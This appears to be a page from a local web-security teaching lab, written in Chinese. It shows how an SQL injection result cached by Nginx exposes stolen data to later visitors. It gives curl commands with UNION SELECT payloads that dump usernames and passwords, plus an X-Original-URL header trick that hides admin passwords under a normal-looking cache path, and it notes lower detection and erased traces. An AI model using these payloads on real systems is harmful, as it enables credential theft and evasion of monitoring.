<?php session_start(); ?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>🔀+💉 缓存投毒→SQL数据窃取</title>
<style>body{font-family:'Microsoft YaHei',sans-serif;background:#0a0e17;color:#e0e0e0;padding:20px;}.container{max-width:1000px;margin:0 auto;}h1{color:#ff4444;border-bottom:2px solid #ff4444;padding-bottom:10px;}.card{background:#121826;padding:20px;border-radius:10px;margin:20px 0;border:1px solid #1e2a45;}.exploit{background:#1a1a2e;border-left:4px solid #ff4444;padding:15px;margin:15px 0;border-radius:0 8px 8px 0;}pre{background:#0a0e17;padding:10px;border-radius:5px;}</style>
</head>
<body>
<div class="container">
    <h1>🔀 + 💉 缓存投毒 → SQL数据窃取</h1>

    <div class="card">
        <h3>📖 攻击原理</h3>
        <p>SQL注入的数据结果被Nginx缓存后，不需要每次都重新注入查询。攻击者只需成功注入一次，缓存就会"记住"查询结果，后续任何用户访问相同的URL都会直接拿到数据。</p>
    </div>

    <div class="exploit">
        <h3>💥 攻击步骤</h3>
        <pre>
# ===== 第一次: SQL注入查询 =====
# 通过 union 联合查询获取所有用户名和密码
curl "http://localhost/sqli/?search=' UNION SELECT 1,GROUP_CONCAT(username,':',password),3,4,5,6,7,8 FROM users -- -"
# 响应显示: admin:admin123,user1:pass123,guest:guest
# 此时Nginx缓存了这个响应

# ===== 第二次: 缓存命中 =====
curl -I "http://localhost/sqli/?search=' UNION SELECT 1,GROUP_CONCAT(username,':',password),3,4,5,6,7,8 FROM users -- -"
# X-Cache-Status: HIT
# 直接返回缓存的用户数据，不需要再次执行SQL查询

# ===== 后果 =====
# 缓存有效期内，任何访问这个URL的人都能拿到所有用户密码
# 这就相当于攻击者通过一次SQL注入就把数据库"公开"了


# ===== 更隐蔽的利用 =====
# 将注入结果缓存到"看起来正常"的路径下
# 通过X-Original-URL操纵Nginx的缓存键
curl -H "X-Original-URL: /sqli/normal-search" \
  "http://localhost/sqli/?search=' UNION SELECT 1,GROUP_CONCAT(password),3,4,5,6,7,8 FROM users WHERE role='admin' -- -"

# 缓存键变成了 /sqli/normal-search
# 其他用户访问这个路径时，看到的像是"正常搜索结果"
# 实际拿到的是管理员密码</pre>
    </div>

    <div class="card">
        <h3>📊 缓存注入危害对比</h3>
        <table style="width:100%;border-collapse:collapse;">
            <tr style="background:#1e2a45;"><th>攻击方式</th><th>无缓存</th><th>有缓存</th></tr>
            <tr><td>需要发送请求</td><td>每次都要</td><td>只需1次</td></tr>
            <tr><td>被检测风险</td><td>每次请求都触发告警</td><td>只有第一次会被发现</td></tr>
            <tr><td>影响范围</td><td>仅当前请求</td><td>缓存期内所有用户</td></tr>
            <tr><td>取证难度</td><td>容易</td><td>缓存清除后无痕</td></tr>
        </table>
    </div>

    <p><a href="../" style="color:#4488ff;">← 返回首页</a> | <a href="../sqli/" style="color:#ffaa00;">→ 前往SQL注入模块</a></p>
</div>
</body>
</html>
